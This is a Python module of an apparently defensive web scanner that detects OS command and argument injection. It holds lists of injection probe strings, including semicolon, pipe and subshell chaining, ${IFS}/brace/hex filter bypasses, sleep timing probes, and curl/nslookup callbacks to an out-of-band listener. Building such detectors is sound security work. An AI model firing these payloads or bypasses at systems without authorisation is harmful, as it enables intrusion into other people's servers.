"""OS Command Injection, Filter-Bypass & Argument Injection detector (passive + active).

Strictly benign and non-destructive:
  - Passive (`detector_fn: passive`): audits captured flows across GET query, POST
    JSON/form bodies, and HTTP headers for Unix/Windows shell & subprocess trace
    leaks plus risky OS utility/command input surfaces.
  - Active (`detector_fn: active`, scope-gated via SafeClient): tests four independent
    non-destructive proof channels gated against baseline & negative controls:
      1. In-band concatenation/subshell/arithmetic evaluation (`ar7k9z''_cmd9x`,
         `$(echo ...)`, `$((1337+3004))`, Windows `cmd` `^` / `set /a`) where literal
         unparsed reflection never matches evaluated output.
      2. HackTricks restriction bypasses (`${IFS}`, brace expansion `{printf,...}`,
         tab + unset-var `$u`/`${u}`, backslash, ANSI-C hex `$'\x65...'`, wildcards).
      3. Modern Argument / Flag Injection (CWE-88) against non-shell `execve`
         utilities (`--help` / invalid-flag differential vs clean negative control).
      4. Jitter-resistant bounded time-based (`sleep 2` / `ping -n 3` vs `0` control
         + repeat confirmation) and OOB DNS/HTTP lookup when `ctx.oob.active`.
"""
from __future__ import annotations

import json
import re
import time
from typing import Any, Callable
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from checks.base import CheckInput
from checks.common import (
    build_evidence,
    clean_req_headers,
    collect_flows,
    flatten_json_strings,
    hdr_map,
    make_finding,
)
from core.http import SafeClient
from core.models import Confidence, Finding, Severity

_now = time.monotonic

_SHELL_ERR_RE = re.compile(
    r"(?i)(/bin/(?:sh|bash|dash|ash|zsh):|sh:\s+\d+:\s+.*(?:not found|syntax error)|"
    r"subprocess\.CalledProcessError|child_process\.|spawnSync|execSync|Exec format error|"
    r"Cannot run program\s+\"|java\.lang\.ProcessBuilder|System\.Diagnostics\.Process|"
    r"syntax error near unexpected token|Unterminated quoted string|command not found|"
    r"is not recognized as an internal or external command|The syntax of the command is incorrect|"
    r"CommandNotFoundException)"
)
_CLI_HELP_RE = re.compile(
    r"(?im)(?:^\s*(?:usage:\s+\S+|options:\s*$|arguments:\s*$)|"
    r"try\s+['\"`].*--help|unrecognized option|unknown option|invalid option|ambiguous option|"
    r"--checkpoint-action|--version\b[^\n]{0,80}\busage\b)"
)
_CMD_PATH_RE = re.compile(
    r"(?i)(/ping|/dig|/nslookup|/traceroute|/convert|/ffmpeg|/exec|/shell|/runcmd|"
    r"/git|/curl|/tar|/rsync|/ssh|/find|/export|/pdf|/diag)"
)
_CMD_STRICT_PARAM_RE = re.compile(r"(?i)^(cmd|command|exec|cli_args|shell|run)$")
_CMD_CONTEXT_PARAM_RE = re.compile(
    r"(?i)^(ping|host|target_host|ip|domain|args|flags|url|uri|repo|branch|file|filename|format|convert|target)$"
)
_STATIC_SKIP_RE = re.compile(r"(?i)\.(?:css|js|png|jpe?g|gif|webp|woff2?|ico|map|svg|mp4|pdf)$")
_DESTRUCTIVE_PATH_RE = re.compile(r"(?i)/(?:delete|remove|destroy|logout|pay|checkout|transfer|reset-password|disable)")

# Format: (probe_name, raw_payload, evaluated_marker, raw_unparsed_fragments)
_ECHO_PROBES: tuple[tuple[str, str, str, tuple[str, ...]], ...] = (
    ("concat_semicolon_quote", ";echo ar7k9z''_cmd9x;", "ar7k9z_cmd9x", ("ar7k9z''_cmd9x",)),
    ("concat_and", "&&echo ar7k9z''_cmd9x", "ar7k9z_cmd9x", ("ar7k9z''_cmd9x",)),
    ("concat_or", "||echo ar7k9z''_cmd9x", "ar7k9z_cmd9x", ("ar7k9z''_cmd9x",)),
    ("pipe_dquote", '|echo ar7k9z""_cmd9x', "ar7k9z_cmd9x", ('ar7k9z""_cmd9x',)),
    ("newline_concat", "\necho ar7k9z''_cmd9x", "ar7k9z_cmd9x", ("ar7k9z''_cmd9x",)),
    ("subshell_dollar", "ar7k9z$(echo _cmd9x)", "ar7k9z_cmd9x", ("$(echo _cmd9x)",)),
    ("subshell_backtick", "ar7k9z`echo _cmd9x`", "ar7k9z_cmd9x", ("`echo _cmd9x`",)),
    ("posix_arith", "ar7$((1337+3004))z", "ar74341z", ("1337+3004",)),
    ("single_quote_break", "';echo ar7k9z\"\"_cmd9x;#", "ar7k9z_cmd9x", ('ar7k9z""_cmd9x',)),
    ("double_quote_break", '";echo ar7k9z\'\'_cmd9x;#', "ar7k9z_cmd9x", ("ar7k9z''_cmd9x",)),
    ("windows_cmd_caret", "& echo ar7k9z^_cmd9x &", "ar7k9z_cmd9x", ("ar7k9z^_cmd9x",)),
    ("windows_cmd_arith", "& cmd /c set /a 1337+3004 &", "4341", ("1337+3004",)),
)

_BYPASS_PROBES: tuple[tuple[str, str, str, tuple[str, ...]], ...] = (
    ("ifs_quote_concat", ";e'c'h'o'${IFS}ar7k9z\"\"_cmd9x;", "ar7k9z_cmd9x", ('ar7k9z""_cmd9x',)),
    ("brace_printf", ";{printf,ar7k9z%s,_cmd9x};", "ar7k9z_cmd9x", ("{printf,ar7k9z%s,_cmd9x}",)),
    ("tab_unset_var", ";e\\c\\h\\o\tar7k9z${u}_cmd9x;", "ar7k9z_cmd9x", ("${u}_cmd9x",)),
    ("ansi_c_hex", ";$'\\x65\\x63\\x68\\x6f'${IFS}ar7k9z''_cmd9x;", "ar7k9z_cmd9x", ("ar7k9z''_cmd9x",)),
    ("wildcard_glob", ";/b?n/e*o${IFS}ar7k9z''_cmd9x;", "ar7k9z_cmd9x", ("ar7k9z''_cmd9x",)),
    ("windows_caret_var", "& e^c^h^o ar7k9z^_cmd9x &", "ar7k9z_cmd9x", ("ar7k9z^_cmd9x",)),
)

_TIME_PROBES: tuple[tuple[str, str, str], ...] = (
    ("posix_sleep", ";sleep 2;", ";sleep 0;"),
    ("posix_ifs_sleep", ";sleep${IFS}2;", ";sleep${IFS}0;"),
    ("posix_brace_sleep", ";{sleep,2};", ";{sleep,0};"),
    ("subshell_sleep", "$(sleep 2)", "$(sleep 0)"),
    ("quoted_sleep", "';sleep 2;#", "';sleep 0;#"),
    ("windows_ping", "& ping -n 3 127.0.0.1 >nul &", "& ping -n 1 127.0.0.1 >nul &"),
)


def _cmd_finding(
    ci: CheckInput,
    *,
    fid: str,
    title: str,
    severity: str,
    confidence: str,
    endpoint: str,
    classification: str,
    methodology: str,
    param: str = "",
    extra: dict[str, Any] | None = None,
    poc: str = "",
    notes: str = "",
) -> Finding:
    ev = build_evidence(
        classification=classification,
        methodology=methodology,
        target=endpoint,
        param=param,
        remediation=(
            "Avoid passing untrusted input to OS command interpreters (`shell=True`, `/bin/sh -c`, `cmd.exe /c`). "
            "Use parameterized native libraries or fixed-command argv arrays (`subprocess.run([...], shell=False)`), "
            "always insert `--` before user-controlled positional arguments, and enforce strict character/pattern allowlists."
        ),
        extra=extra,
    )
    return make_finding(
        ci.signature,
        fid=fid,
        title=title,
        category="command-surface",
        severity=severity,
        confidence=confidence,
        endpoint=endpoint,
        default_ref="OWASP WSTG-INPV-12 / CWE-78 / CWE-88",
        evidence=ev,
        poc=poc,
        notes=notes,
    )


def _set_json_dotted_value(obj: Any, dotted_key: str, new_val: str) -> Any:
    """Return a deep copy of `obj` with a single dotted key path replaced by `new_val`."""
    raw = json.loads(json.dumps(obj))
    cur = raw
    parts = [p for p in dotted_key.split(".") if p]
    if not parts:
        return raw
    for part in parts[:-1]:
        if isinstance(cur, dict) and part in cur:
            cur = cur[part]
        else:
            return raw
    if isinstance(cur, dict) and parts[-1] in cur:
        cur[parts[-1]] = new_val
    return raw


def _extract_cmd_inputs(fr) -> list[tuple[str, str, str]]:
    """Collect prioritized `(surface, key, value)` candidates from query, JSON, form, or headers."""
    p = urlparse(fr.url or "")
    ep = p.path or (fr.path or "").split("?", 1)[0]
    path_hit = bool(_CMD_PATH_RE.search(ep))
    method = (fr.method or "GET").upper()
    out: list[tuple[str, str, str]] = []

    def _score(item: tuple[str, str, str]) -> int:
        _surf, k, _v = item
        if _CMD_STRICT_PARAM_RE.match(k):
            return 0
        if _CMD_CONTEXT_PARAM_RE.match(k) or path_hit:
            return 1
        return 2

    if method == "GET":
        for k, v in parse_qsl(p.query, keep_blank_values=True):
            out.append(("query", k, v))
    elif method == "POST" and fr.req_body:
        raw = fr.req_body or ""
        req_ct = hdr_map(fr.req_headers).get("content-type", "").lower()
        if "json" in req_ct or raw.lstrip().startswith("{"):
            try:
                obj = json.loads(raw)
            except Exception:
                obj = None
            if isinstance(obj, dict):
                for dk, dv in flatten_json_strings(obj):
                    if "[" not in dk:
                        out.append(("json", dk, dv))
        elif "x-www-form-urlencoded" in req_ct or ("=" in raw and not raw.lstrip().startswith("<")):
            for k, v in parse_qsl(raw, keep_blank_values=True):
                out.append(("form", k, v))

    out.sort(key=_score)
    return out


def run_passive(ci: CheckInput) -> list[Finding]:
    """Audit captured flows for Unix/Windows shell errors and risky OS command/CLI input surfaces."""
    out: list[Finding] = []
    seen_err: set[str] = set()
    seen_param: set[tuple[str, str, str]] = set()

    for fr in collect_flows(ci, include_recon=True):
        p = urlparse(fr.url or "")
        ep = p.path or (fr.path or "").split("?", 1)[0]
        body = fr.resp_body or ""
        m_err = _SHELL_ERR_RE.search(body)
        if m_err and ep not in seen_err:
            seen_err.add(ep)
            out.append(_cmd_finding(
                ci,
                fid="command_subprocess_error_leak",
                title=f"OS shell / subprocess error leaked in HTTP response ({ep})",
                severity=Severity.HIGH.value,
                confidence=Confidence.HIGH.value,
                endpoint=ep,
                classification="Leaked Subprocess / Shell Execution Trace",
                methodology="passive_subprocess_error_fingerprint",
                extra={"match": m_err.group(0), "status": fr.status},
                notes="Response reveals underlying OS shell or subprocess execution errors.",
            ))

        path_hit = bool(_CMD_PATH_RE.search(ep))
        for surf, k, _v in _extract_cmd_inputs(fr):
            leaf = k.split(".")[-1]
            is_cmd_param = bool(_CMD_STRICT_PARAM_RE.match(leaf) or (path_hit and _CMD_CONTEXT_PARAM_RE.match(leaf)))
            if is_cmd_param and (ep, surf, k) not in seen_param:
                seen_param.add((ep, surf, k))
                out.append(_cmd_finding(
                    ci,
                    fid="command_execution_input_surface",
                    title=f"High-risk OS utility/command input parameter '{k}' ({surf}) at {ep}",
                    severity=Severity.LOW.value,
                    confidence=Confidence.MEDIUM.value,
                    endpoint=ep,
                    param=k,
                    classification="Command-Execution Input Surface",
                    methodology="passive_command_surface_inventory",
                    extra={"param": k, "surface": surf},
                    notes="Endpoint/parameter pattern commonly maps to subprocess arguments — verify shell=False and `--` separator.",
                ))
    return out


def _build_sender(client: SafeClient, fr, surf: str, key: str) -> Callable[[str, str], tuple[str, Any]]:
    """Construct a safe surface-aware probe sender for query, form, JSON, or header inputs."""
    p = urlparse(fr.url or "")
    hdrs = clean_req_headers(fr.req_headers)

    if surf == "query":
        q_pairs = parse_qsl(p.query, keep_blank_values=True)

        def _send_query(val: str, reason: str):
            mutated = [(pk, val if pk == key else pv) for pk, pv in q_pairs]
            u = urlunparse(p._replace(query=urlencode(mutated)))
            try:
                return u, client.get(u, headers=hdrs, reason=reason)
            except Exception:
                return u, None

        return _send_query

    if surf == "form":
        f_pairs = parse_qsl(fr.req_body or "", keep_blank_values=True)
        post_hdrs = dict(hdrs)
        if not any(hk.lower() == "content-type" for hk in post_hdrs):
            post_hdrs["Content-Type"] = "application/x-www-form-urlencoded"

        def _send_form(val: str, reason: str):
            mutated = [(pk, val if pk == key else pv) for pk, pv in f_pairs]
            try:
                return fr.url, client.post(fr.url, data=urlencode(mutated), headers=post_hdrs, reason=reason)
            except Exception:
                return fr.url, None

        return _send_form

    if surf == "json":
        base_obj = json.loads(fr.req_body or "{}")
        post_hdrs = dict(hdrs)
        if not any(hk.lower() == "content-type" for hk in post_hdrs):
            post_hdrs["Content-Type"] = "application/json"

        def _send_json(val: str, reason: str):
            mutated = _set_json_dotted_value(base_obj, key, val)
            try:
                return fr.url, client.post(
                    fr.url,
                    content=json.dumps(mutated).encode(),
                    headers=post_hdrs,
                    reason=reason,
                )
            except Exception:
                return fr.url, None

        return _send_json

    def _send_header(val: str, reason: str):
        mh = {hk: hv for hk, hv in hdrs.items() if hk.lower() != key.lower()}
        mh[key] = f"https://target.example/{val}" if key == "Referer" else val.replace("\n", " ")
        try:
            return fr.url, client.get(fr.url, headers=mh, reason=reason)
        except Exception:
            return fr.url, None

    return _send_header


def _matches_evaluated_marker(body: str, marker: str, orig_v: str, raw_fragments: tuple[str, ...]) -> bool:
    """Confirm evaluated marker appeared cleanly without raw unparsed probe reflection."""
    if not body or marker not in body or marker in (orig_v or ""):
        return False
    return not any(frag in body for frag in raw_fragments)


def _probe_cmd_input(
    ci: CheckInput,
    send_fn: Callable[[str, str], tuple[str, Any]],
    *,
    ep: str,
    surf: str,
    key: str,
    orig_v: str,
    baseline_body: str,
    is_priority: bool,
    oob,
) -> list[Finding]:
    """Run negative-controlled echo, bypass, argument-injection, time-blind, and OOB probes."""
    t0 = _now()
    _base_u, r_base = send_fn(orig_v or "ar7k9z_ctrl", f"cmdi:baseline:{key}")
    base_elapsed = _now() - t0
    base_text = (r_base.text or "") if r_base is not None else baseline_body

    _ctrl_u, r_ctrl = send_fn(f"{orig_v}ar7k9z_ctrl" if orig_v else "ar7k9z_neg_ctrl", f"cmdi:neg_ctrl:{key}")
    ctrl_text = (r_ctrl.text or "") if r_ctrl is not None else ""
    ctrl_status = getattr(r_ctrl, "status_code", None)
    base_err = _SHELL_ERR_RE.search(base_text or "") or _SHELL_ERR_RE.search(ctrl_text or "")

    waf_seen = False
    leaked_err: Finding | None = None

    def _run_echo_set(
        probes: tuple[tuple[str, str, str, tuple[str, ...]], ...],
        *,
        fid: str,
        label_prefix: str,
    ) -> list[Finding]:
        nonlocal waf_seen, leaked_err
        for variant, payload, marker, raw_frags in probes:
            if marker in (base_text or "") or marker in (ctrl_text or ""):
                continue
            full_val = f"{orig_v}{payload}" if orig_v else payload
            probe_u, r_p = send_fn(full_val, f"cmdi:{variant}:{key}")
            if r_p is None:
                continue
            if r_p.status_code in (403, 406, 429) and ctrl_status == 200:
                waf_seen = True
            p_text = r_p.text or ""
            if _matches_evaluated_marker(p_text, marker, orig_v, raw_frags):
                return [_cmd_finding(
                    ci,
                    fid=fid,
                    title=f"{label_prefix} confirmed via `{key}` ({surf}, {variant}) at {ep}",
                    severity=Severity.CRITICAL.value,
                    confidence=Confidence.HIGH.value,
                    endpoint=ep,
                    param=key,
                    classification=label_prefix,
                    methodology=f"active_cmdi_{variant}_{surf}_with_control",
                    extra={
                        "param": key,
                        "surface": surf,
                        "variant": variant,
                        "probe": payload,
                        "evaluated_marker": marker,
                        "probe_url": probe_u,
                        "ctrl_status": ctrl_status,
                        "status": r_p.status_code,
                    },
                    poc=probe_u,
                    notes="Evaluated shell marker observed without literal unparsed payload reflection and absent from negative control.",
                )]
            if leaked_err is None and not base_err:
                m_e = _SHELL_ERR_RE.search(p_text)
                if m_e:
                    leaked_err = _cmd_finding(
                        ci,
                        fid="command_subprocess_error_leak",
                        title=f"OS shell syntax error triggered via `{key}` ({surf}, {variant}) at {ep}",
                        severity=Severity.HIGH.value,
                        confidence=Confidence.HIGH.value,
                        endpoint=ep,
                        param=key,
                        classification="Triggered OS Shell Execution Error",
                        methodology=f"active_cmdi_error_probe_{variant}_{surf}",
                        extra={
                            "param": key,
                            "surface": surf,
                            "variant": variant,
                            "match": m_e.group(0),
                            "probe_url": probe_u,
                            "ctrl_status": ctrl_status,
                            "status": r_p.status_code,
                        },
                        poc=probe_u,
                        notes="Benign shell metacharacter triggered a fresh OS interpreter error absent in control response.",
                    )
        return []

    # 1) Core OS concatenation / subshell / arithmetic / Windows cmd caret probes
    tier1_probes = _ECHO_PROBES if is_priority else _ECHO_PROBES[:8]
    hits = _run_echo_set(tier1_probes, fid="command_injection_echo_confirmed", label_prefix="OS Command Injection")
    if hits:
        return hits

    # 2) HackTricks restriction bypasses (IFS, braces, tabs/unset vars, hex, wildcards, cmd ^)
    if is_priority or waf_seen or leaked_err is not None:
        hits = _run_echo_set(_BYPASS_PROBES, fid="command_injection_filter_bypass", label_prefix="OS Command Injection (WAF/Filter Bypass)")
        if hits:
            return hits

    # 3) Modern Argument / Flag Injection (CWE-88 against shell-safe execve wrappers)
    if surf != "header" and (is_priority or leaked_err is not None):
        if not _CLI_HELP_RE.search(base_text or "") and not _CLI_HELP_RE.search(ctrl_text or ""):
            for flag in ("--help", "--ar-invalid-flag-9x"):
                flag_u, r_flag = send_fn(flag, f"cmdi:arg_flag:{key}")
                if r_flag is None:
                    continue
                ftext = r_flag.text or ""
                m_arg = _CLI_HELP_RE.search(ftext)
                if m_arg:
                    return [_cmd_finding(
                        ci,
                        fid="command_injection_argument_flag",
                        title=f"CLI Argument / Flag Injection via `{key}` ({surf}, `{flag}`) at {ep}",
                        severity=Severity.HIGH.value,
                        confidence=Confidence.HIGH.value,
                        endpoint=ep,
                        param=key,
                        classification="OS Binary Argument / Flag Injection (CWE-88)",
                        methodology=f"active_argument_flag_{surf}_differential",
                        extra={
                            "param": key,
                            "surface": surf,
                            "probe": flag,
                            "match": m_arg.group(0).strip()[:80],
                            "probe_url": flag_u,
                            "ctrl_status": ctrl_status,
                            "status": r_flag.status_code,
                        },
                        poc=flag_u,
                        notes="Backend OS utility interpreted leading `-` option flag without `--` end-of-options protection.",
                    )]

    # 4) Bounded jitter-resistant blind timing differential (sleep 2 vs sleep 0 control + repeat)
    if surf != "header" and base_elapsed < 0.8 and (is_priority or leaked_err is not None):
        threshold = max(1.8, base_elapsed * 3.0)
        for dialect, delay_pay, zero_pay in _TIME_PROBES:
            val_d = f"{orig_v}{delay_pay}" if orig_v else delay_pay
            t1 = _now()
            delay_u, r_d1 = send_fn(val_d, f"cmdi:time_d1_{dialect}:{key}")
            d1 = _now() - t1
            if r_d1 is None or d1 < threshold:
                continue

            val_z = f"{orig_v}{zero_pay}" if orig_v else zero_pay
            tz = _now()
            _z_u, r_z = send_fn(val_z, f"cmdi:time_zero_{dialect}:{key}")
            dz = _now() - tz
            if r_z is None or dz >= threshold * 0.55:
                continue

            t2 = _now()
            _d2_u, r_d2 = send_fn(val_d, f"cmdi:time_d2_{dialect}:{key}")
            d2 = _now() - t2
            if r_d2 is not None and d2 >= threshold:
                return [_cmd_finding(
                    ci,
                    fid="command_injection_time_blind",
                    title=f"Blind Time-Based OS Command Injection ({dialect}) via `{key}` ({surf}) at {ep}",
                    severity=Severity.CRITICAL.value,
                    confidence=Confidence.HIGH.value,
                    endpoint=ep,
                    param=key,
                    classification=f"Blind Time-Based Command Injection ({dialect})",
                    methodology=f"active_cmdi_time_{dialect}_{surf}_triple_check",
                    extra={
                        "param": key,
                        "surface": surf,
                        "variant": dialect,
                        "probe": delay_pay,
                        "base_s": round(base_elapsed, 3),
                        "delay_s": round(d1, 3),
                        "control_zero_s": round(dz, 3),
                        "repeat_s": round(d2, 3),
                        "probe_url": delay_u,
                        "ctrl_status": ctrl_status,
                        "status": r_d2.status_code,
                    },
                    poc=delay_u,
                    notes="Bounded sleep payload delayed both initial and repeat runs cleanly while 0s control remained fast.",
                )]

    # 5) Blind OOB DNS/HTTP command lookup (strictly benign canary, never exfiltrates data)
    if oob and oob.active:
        for oob_mode, pay_fn in (
            ("curl_ifs", lambda u, _h: f";curl${{IFS}}{u};"),
            ("nslookup_ifs", lambda _u, h: f";nslookup${{IFS}}{h};"),
            ("subshell_curl", lambda u, _h: f"$(curl${{IFS}}{u})"),
            ("windows_nslookup", lambda _u, h: f"& nslookup {h} &"),
        ):
            oob_url, oob_tok = oob.generate_url(f"cmdi_{oob_mode}_{key}")
            oob_host = urlparse(oob_url).netloc or oob_url
            pay = pay_fn(oob_url, oob_host)
            oob_probe_u, r_oob = send_fn(f"{orig_v}{pay}" if orig_v else pay, f"cmdi:oob_{oob_mode}:{key}")
            hits_oob = oob.poll_token(oob_tok)
            if hits_oob:
                return [_cmd_finding(
                    ci,
                    fid="command_injection_oob_confirmed",
                    title=f"Blind OOB OS Command Injection confirmed ({oob_mode}) via `{key}` ({surf}) at {ep}",
                    severity=Severity.CRITICAL.value,
                    confidence=Confidence.HIGH.value,
                    endpoint=ep,
                    param=key,
                    classification=f"Blind OOB Command Injection ({oob_mode})",
                    methodology=f"active_cmdi_oob_{oob_mode}_{surf}_probe",
                    extra={
                        "param": key,
                        "surface": surf,
                        "variant": oob_mode,
                        "oob_url": oob_url,
                        "hits": len(hits_oob),
                        "probe_url": oob_probe_u,
                        "ctrl_status": ctrl_status,
                        "status": getattr(r_oob, "status_code", 200),
                    },
                    poc=oob_probe_u,
                    notes="Target executed benign OS lookup contacting the controlled OOB listener.",
                )]

    return [leaked_err] if leaked_err is not None else []


def run_active(ci: CheckInput) -> list[Finding]:
    """Run non-destructive OS Command Injection & Argument Injection checks across input surfaces."""
    oob = getattr(ci.ctx, "oob", None)
    out: list[Finding] = []
    seen: set[tuple[str, str, str]] = set()
    client = SafeClient(ci.ctx)

    try:
        candidates: list[tuple[int, Any, str, str, str, str, bool]] = []
        hdr_candidates: list[tuple[Any, str, str]] = []
        hdr_eps = 0

        for fr in collect_flows(ci, include_recon=True):
            p = urlparse(fr.url or "")
            ep = p.path or (fr.path or "").split("?", 1)[0]
            if _STATIC_SKIP_RE.search(ep):
                continue
            method = (fr.method or "GET").upper()
            if method == "POST" and (_DESTRUCTIVE_PATH_RE.search(ep) or not hasattr(client, "post")):
                continue

            path_hit = bool(_CMD_PATH_RE.search(ep))
            base_body = fr.resp_body or ""
            for surf, key, orig_v in _extract_cmd_inputs(fr):
                leaf = key.split(".")[-1]
                is_pri = bool(path_hit or _CMD_STRICT_PARAM_RE.match(leaf) or _CMD_CONTEXT_PARAM_RE.match(leaf))
                rank = 0 if _CMD_STRICT_PARAM_RE.match(leaf) else (1 if is_pri else (2 if surf in ("form", "json") else 3))
                candidates.append((rank, fr, ep, surf, key, orig_v, is_pri))

            if method == "GET" and path_hit and hdr_eps < 2:
                hdr_eps += 1
                hdr_candidates.append((fr, ep, base_body))

        candidates.sort(key=lambda item: item[0])

        for input_idx, (_rank, fr, ep, surf, key, orig_v, is_pri) in enumerate(candidates):
            if (ep, surf, key) in seen or len(seen) >= 20:
                continue
            seen.add((ep, surf, key))
            send_fn = _build_sender(client, fr, surf, key)
            out.extend(_probe_cmd_input(
                ci,
                send_fn,
                ep=ep,
                surf=surf,
                key=key,
                orig_v=orig_v,
                baseline_body=fr.resp_body or "",
                is_priority=is_pri or (input_idx < 10),
                oob=oob,
            ))

        # Utility/CGI HTTP Request Header probes (Referer / User-Agent / X-Forwarded-Host)
        for fr, ep, base_body in hdr_candidates:
            for req_h in ("User-Agent", "Referer", "X-Forwarded-Host"):
                if (ep, "header", req_h) in seen or len(seen) >= 20:
                    continue
                seen.add((ep, "header", req_h))
                send_fn = _build_sender(client, fr, "header", req_h)
                hits_h = _probe_cmd_input(
                    ci,
                    send_fn,
                    ep=ep,
                    surf="header",
                    key=req_h,
                    orig_v="",
                    baseline_body=base_body,
                    is_priority=False,
                    oob=oob,
                )
                if hits_h:
                    out.extend(hits_h)
                    break
    finally:
        client.close()
    return out


def run(ci: CheckInput) -> list[Finding]:
    if ci.signature.get("detector_fn") == "active":
        return run_active(ci)
    return run_passive(ci)
